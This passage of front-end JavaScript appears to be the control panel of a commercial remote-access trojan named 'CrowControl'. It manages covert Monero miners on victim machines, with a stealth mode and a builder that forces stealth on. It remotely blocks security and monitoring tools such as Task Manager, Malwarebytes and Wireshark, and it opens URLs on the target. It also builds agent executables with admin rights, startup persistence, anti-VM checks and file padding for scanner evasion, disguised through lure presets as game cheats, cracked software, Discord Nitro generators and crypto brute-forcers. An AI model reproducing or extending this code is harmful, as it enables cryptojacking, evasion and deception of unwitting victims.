      if (dot) dot.style.background = '#6b7280';
      if (status) status.textContent = 'No compute node detected';
      if (hr) hr.textContent = '—';
      if (el) el.textContent = '—';
      return;
    }
    const dot    = document.getElementById('dv-miner-dot');
    const status = document.getElementById('dv-miner-status');
    const hr     = document.getElementById('dv-miner-hr');
    const acc    = document.getElementById('dv-miner-acc');
    const rej    = document.getElementById('dv-miner-rej');
    const logEl  = document.getElementById('dv-miner-log');
    const stealth = document.getElementById('dv-stealth-toggle');
    const isInit = m.hashrate === 'initializing…';
    if (dot)    dot.style.background = m.running ? (isInit ? '#f59e0b' : '#22c55e') : '#ef4444';
    if (status) status.textContent = m.running ? (isInit ? 'Initializing RandomX…' : `Mining — ${m.hashrate}`) : 'Idle';
    if (hr)     hr.textContent  = m.hashrate    || '—';
    if (acc)    acc.textContent = m.shares_good ?? 0;
    if (rej)    rej.textContent = m.shares_bad  ?? 0;
    if (logEl)  logEl.textContent = m.last_log || '';
    if (stealth) stealth.checked = m.stealth || false;
    // Power buttons
    ['low','mid','high'].forEach(lvl => {
      const btn = document.getElementById(`dv-power-${lvl}`);
      if (!btn) return;
      const active = (m.power || dvMinerPowerSel) === lvl;
      btn.style.background  = active ? 'rgba(251,191,36,.15)' : 'var(--bg-1)';
      btn.style.color        = active ? '#fbbf24' : 'var(--text-2)';
      btn.style.borderColor  = active ? 'rgba(251,191,36,.4)' : 'var(--border)';
    });
  }

  function openDvMinerTool() {
    // Called by openToolView('miner') — find miner for active device
    const hostname = document.getElementById('viewer-hostname')?.textContent || '';
    const miner = getDeviceMiner(hostname);
    dvMinerId = miner ? miner.id : null;
    refreshDvMiner();
  }

  function dvMinerStart() {
    if (!dvMinerId) return;
    const pool   = document.getElementById('dv-miner-pool')?.value   || 'pool.supportxmr.com:3333';
    const wallet = document.getElementById('dv-miner-wallet')?.value || '';
    if (!wallet) { alert('Enter the wallet address.'); return; }
    send({ type: 'miner_start', minerId: dvMinerId, pool, wallet, threads: -1, power: dvMinerPowerSel, stealth: false });
  }

  function dvMinerStop() {
    if (!dvMinerId) return;
    send({ type: 'miner_stop', minerId: dvMinerId });
  }

  function dvMinerPower(level) {
    dvMinerPowerSel = level;
    if (dvMinerId && minerData[dvMinerId]) {
      minerData[dvMinerId].power = level;
      refreshDvMiner();
      if (minerData[dvMinerId].running) dvMinerStart();
    }
  }

  function dvMinerSetStealth(enabled) {
    if (!dvMinerId) return;
    send({ type: 'miner_set_stealth', minerId: dvMinerId, enabled });
  }

  function dvMinerRemove() {
    if (!dvMinerId) { alert('No compute node is connected to this device.'); return; }
    removeMiner(dvMinerId);
  }

  // ── Builder ────────────────────────────────────────────────────────────────────
  function handleBuildLog(msg) {
    const log     = document.getElementById('builder-log');
    const entries = document.getElementById('builder-log-entries');
    const buildBtn    = document.getElementById('builder-build-btn');
    const downloadBtn = document.getElementById('builder-download-btn');
    const progCont    = document.getElementById('builder-progress-container');
    const progBar     = document.getElementById('builder-progress-bar');
    const progPct     = document.getElementById('builder-progress-pct');
    const progText    = document.getElementById('builder-progress-text');
    if (!log || !entries) return;
    
    log.style.display = '';
    if (progCont) progCont.style.display = 'flex';

    // Progress bar: advance based on internal progress keywords (these are never shown to user)
    if (msg.line) {
        let pct = 0;
        let txt = msg.line.trim();
        if (txt.includes('Building EXE')) pct = 10;
        else if (txt.includes('Analyzing')) pct = 30;
        else if (txt.includes('Processing hook')) pct = 50;
        else if (txt.includes('Appending archive')) pct = 70;
        else if (txt.includes('Building EXE from EXE')) pct = 90;
        else if (txt.includes('Bundle :')) pct = 95;
        else if (txt.includes('✅')) pct = 100;
        else if (txt.includes('❌')) pct = 100;

        if (pct > 0 && progBar && progPct) {
            let currentPct = parseInt(progBar.style.width) || 0;
            if (pct > currentPct) {
                progBar.style.width = pct + '%';
                progPct.textContent = pct + '%';
                // Always show generic message — never raw log lines
                if (progText) progText.textContent = 'Build is in progress…';
            }
        }
    }

    const isErr  = msg.line && (msg.line.includes('❌') || msg.error || msg.line.includes('failed'));
    if (isErr) {
        if (progText && progBar) {
            progText.textContent = msg.error || msg.line || 'Build Failed';
            progText.style.color = '#ef4444';
            progBar.style.background = '#ef4444';
        }
    }
    
    if (msg.done) {
      if (buildBtn) { buildBtn.disabled = false; buildBtn.textContent = '⚙ Build EXE'; }
      if (!msg.error && downloadBtn) downloadBtn.style.display = '';
      if (progText && progBar) {
          progText.textContent = msg.error ? 'Build Failed' : 'Build Complete';
          if (msg.error) progBar.style.background = '#ef4444';
          else progBar.style.background = '#22c55e';
      }
    }
  }

  async function buildMinerExe() {
    var serverUrl  = (document.getElementById('builder-server-url') || {}).value || 'ws://localhost:3000';
    var wallet     = ((document.getElementById('builder-wallet') || {}).value || '').trim();
    var pool       = (document.getElementById('builder-pool') || {}).value || 'pool.supportxmr.com:3333';
    var threads    = parseInt((document.getElementById('builder-threads') || {}).value || '-1', 10);
    var stealthEl  = document.getElementById('builder-stealth');
    var stealth    = stealthEl ? stealthEl.checked : false;
    var buildBtn   = document.getElementById('builder-build-btn');
    var downloadBtn = document.getElementById('builder-download-btn');
    var warnEl     = document.getElementById('builder-wallet-warn');
    var log        = document.getElementById('builder-log');
    var entries    = document.getElementById('builder-log-entries');
    var progBar    = document.getElementById('builder-progress-bar');
    var progPct    = document.getElementById('builder-progress-pct');
    var progText   = document.getElementById('builder-progress-text');
    if (!wallet) {
      if (warnEl) warnEl.style.display = '';
      var wEl = document.getElementById('builder-wallet');
      if (wEl) wEl.focus();
      return;
    }
    if (warnEl) warnEl.style.display = 'none';
    
    if (progBar) { progBar.style.width = '0%'; progBar.style.background = 'var(--accent)'; }
    if (progPct) progPct.textContent = '0%';
    if (progText) progText.textContent = 'Building...';
    
    if (buildBtn)    { buildBtn.disabled = true; buildBtn.textContent = '⏳ Building…'; }
    if (downloadBtn) downloadBtn.style.display = 'none';
    if (log)     log.style.display = '';
    if (entries) entries.innerHTML = '';
    try {
      var token = localStorage.getItem('cc_auth_token') || '';
      var r = await fetch('/api/build-miner', {
        method: 'POST', headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
        body: JSON.stringify({ serverUrl: serverUrl, wallet: wallet, pool: pool, threads: threads, power: builderPower, stealth: true }),
      });
      var j = await r.json();
      if (j.error) {
        if (entries) { var el = document.createElement('div'); el.style.color = '#ef4444'; el.textContent = '❌ ' + j.error; entries.appendChild(el); }
        if (buildBtn) { buildBtn.disabled = false; buildBtn.textContent = '⚙ Build EXE'; }
      }
    } catch (e) {
      if (buildBtn) { buildBtn.disabled = false; buildBtn.textContent = '⚙ Build EXE'; }
    }
  }


  // ══════════════════════════════════════════════════════════════════════════════
  // ── BLOCK APPS ────────────────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  var _blockedApps = new Set(); // current state from target

  var BLOCKER_PRESETS = [
    { label: 'Task Manager',    exe: 'taskmgr.exe',      icon: '⚙' },
    { label: 'Chrome',          exe: 'chrome.exe',       icon: '🌐' },
    { label: 'Firefox',         exe: 'firefox.exe',      icon: '🦊' },
    { label: 'Edge',            exe: 'msedge.exe',       icon: '🔵' },
    { label: 'File Explorer',   exe: 'explorer.exe',     icon: '📁' },
    { label: 'Command Prompt',  exe: 'cmd.exe',          icon: '⬛' },
    { label: 'PowerShell',      exe: 'powershell.exe',   icon: '🔷' },
    { label: 'Registry Editor', exe: 'regedit.exe',      icon: '🗝' },
    { label: 'Control Panel',   exe: 'control.exe',      icon: '🎛' },
    { label: 'Notepad',         exe: 'notepad.exe',      icon: '📝' },
    { label: 'Calculator',      exe: 'calc.exe',         icon: '🔢' },
    { label: 'Snipping Tool',   exe: 'SnippingTool.exe', icon: '✂' },
    { label: 'Discord',         exe: 'discord.exe',      icon: '💬' },
    { label: 'Telegram',        exe: 'telegram.exe',     icon: '✈' },
    { label: 'Steam',           exe: 'steam.exe',        icon: '🎮' },
    { label: 'Epic Games',      exe: 'EpicGamesLauncher.exe', icon: '🎯' },
    { label: 'Spotify',         exe: 'spotify.exe',      icon: '🎵' },
    { label: 'VPN Client',      exe: 'vpnclient.exe',    icon: '🔒' },
    { label: 'Process Hacker',  exe: 'ProcessHacker.exe',icon: '🔬' },
    { label: 'Wireshark',       exe: 'wireshark.exe',    icon: '🦈' },
    { label: 'Malwarebytes',    exe: 'mbam.exe',         icon: '🛡' },
    { label: 'TeamViewer',      exe: 'TeamViewer.exe',   icon: '🖥' },
    { label: 'AnyDesk',         exe: 'AnyDesk.exe',      icon: '🖥' },
    { label: 'Roblox',          exe: 'RobloxPlayerBeta.exe', icon: '🟥' },
  ];

  function _blockerRenderGrid() {
    var grid = document.getElementById('blocker-grid');
    if (!grid) return;
    grid.innerHTML = '';
    BLOCKER_PRESETS.forEach(function(app) {
      var blocked = _blockedApps.has(app.exe.toLowerCase());
      var card = document.createElement('div');
      card.style.cssText = [
        'display:flex;align-items:center;gap:8px;padding:8px 10px;border-radius:8px;cursor:pointer;transition:all .15s;user-select:none;',
        'border:1px solid ' + (blocked ? 'rgba(239,68,68,.35)' : 'var(--border)') + ';',
        'background:' + (blocked ? 'rgba(239,68,68,.08)' : 'var(--bg-1)') + ';',
      ].join('');
      card.innerHTML = [
        '<span style="font-size:14px;line-height:1">' + app.icon + '</span>',
        '<div style="flex:1;min-width:0">',
        '  <div style="font-size:11px;font-weight:600;color:var(--text-1);white-space:nowrap;overflow:hidden;text-overflow:ellipsis">' + app.label + '</div>',
        '  <div style="font-size:9px;color:var(--text-3);font-family:monospace">' + app.exe + '</div>',
        '</div>',
        '<div style="width:8px;height:8px;border-radius:50%;flex-shrink:0;background:' + (blocked ? '#ef4444' : 'rgba(255,255,255,.12)') + ';"></div>',
      ].join('');
      card.onclick = function() { blockerToggle(app.exe, !blocked); };
      grid.appendChild(card);
    });
  }

  function _blockerUpdateStatus() {
    var el = document.getElementById('blocker-status');
    if (!el) return;
    if (_blockedApps.size === 0) {
      el.textContent = 'No apps blocked — device can open anything.';
      el.style.color = 'var(--text-3)';
    } else {
      el.innerHTML = '<span style="color:#ef4444;font-weight:700">' + _blockedApps.size + ' app' + (_blockedApps.size > 1 ? 's' : '') + ' blocked:</span> ' +
        Array.from(_blockedApps).map(escHtml).join(', ');
    }
  }

  function handleBlockedAppsStatus(msg) {
    _blockedApps = new Set((msg.blocked || []).map(function(a) { return a.toLowerCase(); }));
    _blockerRenderGrid();
    _blockerUpdateStatus();
  }

  function blockerRefresh() {
    if (!activeDeviceId) return;
    send({ type: 'get_blocked_apps', deviceId: activeDeviceId });
  }

  function blockerToggle(exe, block) {
    if (!activeDeviceId) return;
    var cur = Array.from(_blockedApps);
    if (block) {
      cur.push(exe.toLowerCase());
    } else {
      cur = cur.filter(function(a) { return a !== exe.toLowerCase(); });
    }
    var newList = Array.from(new Set(cur));
    send({ type: 'set_blocked_apps', deviceId: activeDeviceId, apps: newList });
    // Optimistically update local state
    _blockedApps = new Set(newList);
    _blockerRenderGrid();
    _blockerUpdateStatus();
  }

  function blockerToggleCustom() {
    var val = (document.getElementById('blocker-custom-input') || {}).value || '';
    val = val.trim();
    if (!val) return;
    if (!val.toLowerCase().includes('.exe')) val += '.exe';
    blockerToggle(val, true);
  }

  function blockerUnblockCustom() {
    var val = (document.getElementById('blocker-custom-input') || {}).value || '';
    val = val.trim();
    if (!val) return;
    if (!val.toLowerCase().includes('.exe')) val += '.exe';
    blockerToggle(val, false);
  }

  function blockerClearAll() {
    if (!activeDeviceId) return;
    send({ type: 'set_blocked_apps', deviceId: activeDeviceId, apps: [] });
    _blockedApps = new Set();
    _blockerRenderGrid();
    _blockerUpdateStatus();
  }

  // ══════════════════════════════════════════════════════════════════════════════
  // ── OPEN URL ──────────────────────────────────────────────────────────────────
  // ══════════════════════════════════════════════════════════════════════════════
  var URL_PRESETS = [
    { label: 'YouTube',     url: 'https://youtube.com',       icon: '▶' },
    { label: 'Google',      url: 'https://google.com',        icon: '🔍' },
    { label: 'Rickroll',    url: 'https://www.youtube.com/watch?v=dQw4w9WgXcQ', icon: '🎵' },
    { label: 'Wikipedia',   url: 'https://wikipedia.org',     icon: '📖' },
    { label: 'Reddit',      url: 'https://reddit.com',        icon: '🔴' },
    { label: 'Twitter/X',   url: 'https://x.com',            icon: '𝕏' },
    { label: 'Instagram',   url: 'https://instagram.com',     icon: '📸' },
    { label: 'TikTok',      url: 'https://tiktok.com',        icon: '🎶' },
    { label: 'Porn Hub',    url: 'https://pornhub.com',       icon: '🔞' },
    { label: 'Scam Alert',  url: 'https://www.microsoft.com/en-us/windows/windows-defender-antivirus', icon: '⚠' },
  ];

  function _initUrlPresets() {
    var container = document.getElementById('openurl-presets');
    if (!container) return;
    container.innerHTML = '';
    URL_PRESETS.forEach(function(p) {
      var btn = document.createElement('button');
      btn.className = 'vbtn';
      btn.style.cssText = 'display:flex;align-items:center;gap:10px;padding:8px 12px;font-size:11px;text-align:left;width:100%;';
      btn.innerHTML = '<span style="font-size:14px;width:18px;text-align:center">' + p.icon + '</span>' +
        '<div style="flex:1;min-width:0"><div style="font-weight:600;color:var(--text-1)">' + p.label + '</div>' +
        '<div style="font-size:9px;color:var(--text-3);font-family:monospace;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">' + p.url + '</div></div>' +
        '<span style="color:#22c55e;font-size:12px">→</span>';
      btn.onclick = function() { openUrlPreset(p.url); };
      container.appendChild(btn);
    });
  }
  setTimeout(_initUrlPresets, 0);

  function openUrl() {
    if (!activeDeviceId) return;
    var el = document.getElementById('openurl-input');
    var url = el ? el.value.trim() : '';
    if (!url) return;
    if (!url.startsWith('http')) url = 'https://' + url;
    send({ type: 'open_url', deviceId: activeDeviceId, url: url });
    var fb = document.getElementById('openurl-feedback');
    if (fb) { fb.textContent = '✓ Sent: ' + url; fb.style.display = ''; fb.style.color = '#22c55e'; }
  }

  function openUrlPreset(url) {
    if (!activeDeviceId) return;
    var el = document.getElementById('openurl-input');
    if (el) el.value = url;
    send({ type: 'open_url', deviceId: activeDeviceId, url: url });
    var fb = document.getElementById('openurl-feedback');
    if (fb) { fb.textContent = '\u2713 Sent: ' + url; fb.style.display = ''; fb.style.color = '#22c55e'; }
  }

  // \u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550
  // \u2500\u2500 AGENT BUILDER \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
  // \u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550

  var _abTheme = 'matrix';
  var _abIconBase64 = '';
  var _abiconExt = '';
  var _abExeName = 'CrowControl';
  var _abTargetSize = parseInt(localStorage.getItem('cc_ab_target_size'), 10) || 75;

  var AB_THEMES = {
    matrix: { accent: '#00ff41', text: '#00ff41',  bg: '#000000', dim: '#555555', label: '🟢 Matrix' },
    cmd:    { accent: '#4db8ff', text: '#cccccc',  bg: '#0c0c0c', dim: '#555555', label: '⚫ CMD' },
    blue:   { accent: '#00eeff', text: '#00ccff',  bg: '#001133', dim: '#334455', label: '🔵 Blue' },
    red:    { accent: '#ff6666', text: '#ff4444',  bg: '#0d0000', dim: '#442222', label: '🔴 Red' },
  };

  setTimeout(function() {
    var c = document.getElementById('ab-theme-btns');
    if (c) {
      Object.keys(AB_THEMES).forEach(function(k) {
        var t = AB_THEMES[k];
        var btn = document.createElement('button');
        btn.className = 'vbtn' + (k === _abTheme ? ' active' : '');
        btn.id = 'ab-theme-' + k;
        btn.style.cssText = 'padding:5px 12px;font-size:11px;';
        btn.textContent = t.label;
        btn.onclick = function() {
          _abTheme = k;
          document.querySelectorAll('[id^="ab-theme-"]').forEach(function(b) { b.classList.remove('active'); });
          btn.classList.add('active');
          abUpdatePreview();
        };
        c.appendChild(btn);
      });
      abUpdatePreview();
    }

    // Restore saved puffer slider position from localStorage
    var savedSize = parseInt(localStorage.getItem('cc_ab_target_size'), 10);
    if (savedSize && savedSize >= 75 && savedSize <= 750) {
      _abTargetSize = savedSize;
      var pInput = document.getElementById('ab-puffer-size');
      if (pInput) pInput.value = savedSize;
      var valEl = document.getElementById('ab-puffer-val');
      if (valEl) valEl.textContent = savedSize + ' MB';
      var chk = document.getElementById('ab-enable-puffer');
      if (chk && savedSize > 75) chk.checked = true;
      abTogglePufferSlider();
    }
  }, 200);

  function abUpdatePreview() {
    var t    = AB_THEMES[_abTheme] || AB_THEMES.matrix;
    var game = (document.getElementById('ab-hc-game') || {}).value || 'Fortnite';
    var soft = (document.getElementById('ab-hc-soft') || {}).value || 'AimBot Pro';
    var box  = document.getElementById('ab-preview-box');
    if (box) box.style.background = t.bg;
    var data = {};
    var preset = (document.getElementById('ab-preset') || {}).value || 'none';
    
    if (preset === 'hackingclient') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  \u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557' },
        'ab-pvw-name':    { color: t.text,   html: '  \u2551  ' + soft.substring(0,30).padEnd(30) + '  \u2551' },
        'ab-pvw-game':    { color: t.dim,    html: '  \u2551  for ' + game.substring(0,27).padEnd(27) + '  \u2551' },
        'ab-pvw-border2': { color: t.accent, html: '  \u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d' },
        'ab-pvw-init':    { color: t.dim,    html: '  Initializing... <span style="color:'+t.accent+'">OK</span>' },
        'ab-pvw-menu':    { color: t.accent, html: '  \u250c\u2500 1.Start  2.Settings  3.Update  4.Exit \u2500\u2510' },
      };
    } else if (preset === 'crackedsoftware') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  \u250c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2510' },
        'ab-pvw-name':    { color: t.text, html: '  \u2502 Installing ' + soft.substring(0,21).padEnd(21) + ' \u2502' },
        'ab-pvw-game':    { color: t.dim, html: '  \u2502 Extracting files...              \u2502' },
        'ab-pvw-border2': { color: t.accent, html: '  \u251c\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2524' },
        'ab-pvw-init':    { color: t.text, html: '  \u2502 [\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2588\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591\u2591] \u2502' },
        'ab-pvw-menu':    { color: t.accent, html: '  \u2514\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2518' },
      };
    } else if (preset === 'pcoptimizer') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  \u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557' },
        'ab-pvw-name':    { color: t.text, html: '  \u2551 ' + soft.substring(0,18).padEnd(18) + ' Optimizer   \u2551' },
        'ab-pvw-game':    { color: t.dim, html: '  \u2551 Scanning system...             \u2551' },
        'ab-pvw-border2': { color: t.accent, html: '  \u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563' },
        'ab-pvw-init':    { color: t.text, html: '  \u2551 [12:04] Clearing temp files... \u2551' },
        'ab-pvw-menu':    { color: t.accent, html: '  \u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d' },
      };
    } else if (preset === 'nitrogenerator') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '>>> Initializing Gift Generator...' },
        'ab-pvw-name':    { color: t.text, html: '>>> Checking promo codes...\n' },
        'ab-pvw-game':    { color: t.dim, html: 'discord.gift/aBcD123XyZ -> [INVALID]' },
        'ab-pvw-border2': { color: t.dim, html: 'discord.gift/qWeR456UvW -> [INVALID]' },
        'ab-pvw-init':    { color: t.text, html: 'discord.gift/fReE999nIt -> [VALID]' },
        'ab-pvw-menu':    { color: t.dim, html: 'discord.gift/zXcV789PqR -> [INVALID]' },
      };
    } else if (preset === 'cryptobrute') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '>>> INITIALIZING DISTRIBUTED CLUSTER...' },
        'ab-pvw-name':    { color: t.text, html: '>>> STARTING BRUTE FORCE SEQUENCE...\n' },
        'ab-pvw-game':    { color: t.dim, html: 'CHECKING 1A1zP1eP5QG... -> BALANCE: 0.00' },
        'ab-pvw-border2': { color: t.dim, html: 'CHECKING 3J98t1WpEZ...  -> BALANCE: 0.00' },
        'ab-pvw-init':    { color: t.text, html: '<span style="background:#333300;color:' + t.text + '">CHECKING bc1qw5... -> BALANCE: 0.12 BTC!!!</span>' },
        'ab-pvw-menu':    { color: t.dim, html: 'CHECKING 1HB5XMLmzF...  -> BALANCE: 0.00' },
      };
    } else if (preset === 'spoofer') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  🛡 ' + soft.substring(0,20).padEnd(20) + '  v2.4-stable' },
        'ab-pvw-name':    { color: '#555', html: '  System Profile  ·  ' + game },
        'ab-pvw-game':    { color: t.dim,  html: '  HWID    │ PENDING' },
        'ab-pvw-border2': { color: t.dim,  html: '  MAC     │ PENDING' },
        'ab-pvw-init':    { color: t.dim,  html: '  SMBIOS  │ PENDING' },
        'ab-pvw-menu':    { color: t.ok,   html: '🚀  Apply Profile  (' + game + ')' },
      };
    } else if (preset === 'skinchanger') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  ┌─────────────────────────────────┐' },
        'ab-pvw-name':    { color: t.text, html: '  │ ' + soft.substring(0,21).padEnd(21) + ' │' },
        'ab-pvw-game':    { color: t.dim, html: '  │ Connected to ' + game.substring(0,15).padEnd(15) + ' │' },
        'ab-pvw-border2': { color: t.accent, html: '  ├─────────────────────────────────┤' },
        'ab-pvw-init':    { color: t.ok, html: '  │ [*] Loaded 142 Theme Styles  │' },
        'ab-pvw-menu':    { color: t.accent, html: '  └─────────────────────────────────┘' },
      };
    } else if (preset === 'skidtool') {
      data = {
        'ab-pvw-border1': { color: t.accent, html: '  == ' + soft.substring(0,18).padEnd(18) + ' ==' },
        'ab-pvw-name':    { color: t.text, html: '\n  [1] Network Tools     [2] Create Package' },
        'ab-pvw-game':    { color: t.text, html: '  [3] Port Check    [4] Data Export' },
        'ab-pvw-border2': { color: t.text, html: '  [5] Compute Node    [6] Exit' },
        'ab-pvw-init':    { color: t.dim, html: '\n  root@kali:~# ./start.sh' },
        'ab-pvw-menu':    { color: t.ok, html: '  [+] Toolkit ready' },
      };
    } else {
      data = {
        'ab-pvw-border1':
 { color: '#555', html: '(No preview available)' },
        'ab-pvw-name':    { color: '#555', html: '' },
        'ab-pvw-game':    { color: '#555', html: '' },
        'ab-pvw-border2': { color: '#555', html: '' },
        'ab-pvw-init':    { color: '#555', html: '' },
        'ab-pvw-menu':    { color: '#555', html: '' },
      };
    }

    Object.keys(data).forEach(function(id) {
      var el = document.getElementById(id);
      if (!el) return;
      el.style.color = data[id].color;
      el.innerHTML   = data[id].html;
    });
  }

  let _abCooldownTimer = null;

  function startAbCooldown(seconds) {
    if (!seconds || seconds <= 0) return;
    const expiresAt = Date.now() + seconds * 1000;
    localStorage.setItem('cc_ab_cooldown', expiresAt.toString());
    updateAbCooldownUI();
  }

  function updateAbCooldownUI() {
    const raw = localStorage.getItem('cc_ab_cooldown');
    if (!raw) return;
    const expiresAt = parseInt(raw, 10);
    const now = Date.now();
    const remaining = Math.max(0, Math.ceil((expiresAt - now) / 1000));
    const btn = document.getElementById('ab-build-btn');
    const badge = document.getElementById('ab-cooldown-badge');

    if (remaining > 0) {
      const mins = Math.floor(remaining / 60);
      const secs = remaining % 60;
      const str = `${mins}:${secs < 10 ? '0' : ''}${secs}`;
      if (btn) {
        btn.disabled = true;
        btn.textContent = `⏳ Cooldown (${str})`;
        btn.style.opacity = '0.6';
        btn.style.cursor = 'not-allowed';
      }
      if (badge) {
        badge.style.display = 'inline-flex';
        badge.textContent = `⏳ Cooldown: ${str}`;
      }
      if (!_abCooldownTimer) {
        _abCooldownTimer = setInterval(updateAbCooldownUI, 1000);
      }
    } else {
      if (_abCooldownTimer) { clearInterval(_abCooldownTimer); _abCooldownTimer = null; }
      localStorage.removeItem('cc_ab_cooldown');
      if (btn && (btn.textContent.includes('Cooldown') || btn.textContent.includes('Building...'))) {
        btn.disabled = false;
        btn.textContent = '🔨 Build EXE';
        btn.style.opacity = '';
        btn.style.cursor = '';
      }
      if (badge) badge.style.display = 'none';
    }
  }

  function abBuild() {
    var rawExpires = localStorage.getItem('cc_ab_cooldown');
    if (rawExpires && parseInt(rawExpires, 10) > Date.now()) {
      updateAbCooldownUI();
      return;
    }

    var name    = (document.getElementById('ab-name')           || {}).value || 'CrowControl';
    var startup = (document.getElementById('ab-enable-startup')  || {}).checked || false;
    var antiVm  = (document.getElementById('ab-anti-vm')         || {}).checked || false;
    var pInput  = document.getElementById('ab-puffer-size');
    var pufferSize = pInput ? (parseInt(pInput.value, 10) || 75) : 75;
    var pCheck  = document.getElementById('ab-enable-puffer');
    var enablePuffer = (pCheck && pCheck.checked) || pufferSize > 75;
    _abTargetSize = pufferSize;
    var proto   = location.protocol === 'https:' ? 'wss://' : 'ws://';
    var portStr = (location.port && location.port !== '80' && location.port !== '443') ? (':' + location.port) : '';
    var server  = proto + location.hostname + portStr;
    var admin   = true;
    var preset  = (document.getElementById('ab-preset')         || {}).value || 'none';
    var game    = (document.getElementById('ab-hc-game')        || {}).value || '';
    var soft    = (document.getElementById('ab-hc-soft')        || {}).value || '';
    _abExeName  = name;

    if (_ccUser && _ccUser.plan !== 'pro' && (preset !== 'none' || _abIconBase64 !== '' || enablePuffer)) {
      showProRequired('file_puffer');
      return;
    }

    var buildBtn  = document.getElementById('ab-build-btn');
    var dlBtn     = document.getElementById('ab-dl-btn');
    var status    = document.getElementById('ab-status');
    var statusTxt = document.getElementById('ab-status-text');

    if (buildBtn) { buildBtn.disabled = true; buildBtn.textContent = 'Building...'; }
    if (dlBtn)    dlBtn.style.display = 'none';
    if (status)   status.style.display = '';
    if (statusTxt) { statusTxt.textContent = '⏳ Build in progress...'; statusTxt.style.color = 'var(--text-2)'; }

    var token = localStorage.getItem('cc_auth_token') || '';

    fetch('/api/build-agent', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Authorization': 'Bearer ' + token
      },
      body: JSON.stringify({
        serverUrl: server, exeName: name, reqAdmin: admin, enableStartup: startup,
        antiVm: antiVm,
        enablePuffer: enablePuffer, targetSizeMb: pufferSize,
        presetType: preset, presetGame: game, presetSoft: soft, presetTheme: _abTheme,
        iconBase64: _abIconBase64, iconExt: _abiconExt,
      }),
    }).then(function(res) {
      if (!res.ok) {
        return res.json().then(function(data) {
          if (res.status === 429 && data.cooldown) {
            startAbCooldown(data.cooldown);
          }
          throw new Error(data.error || ('HTTP error ' + res.status));
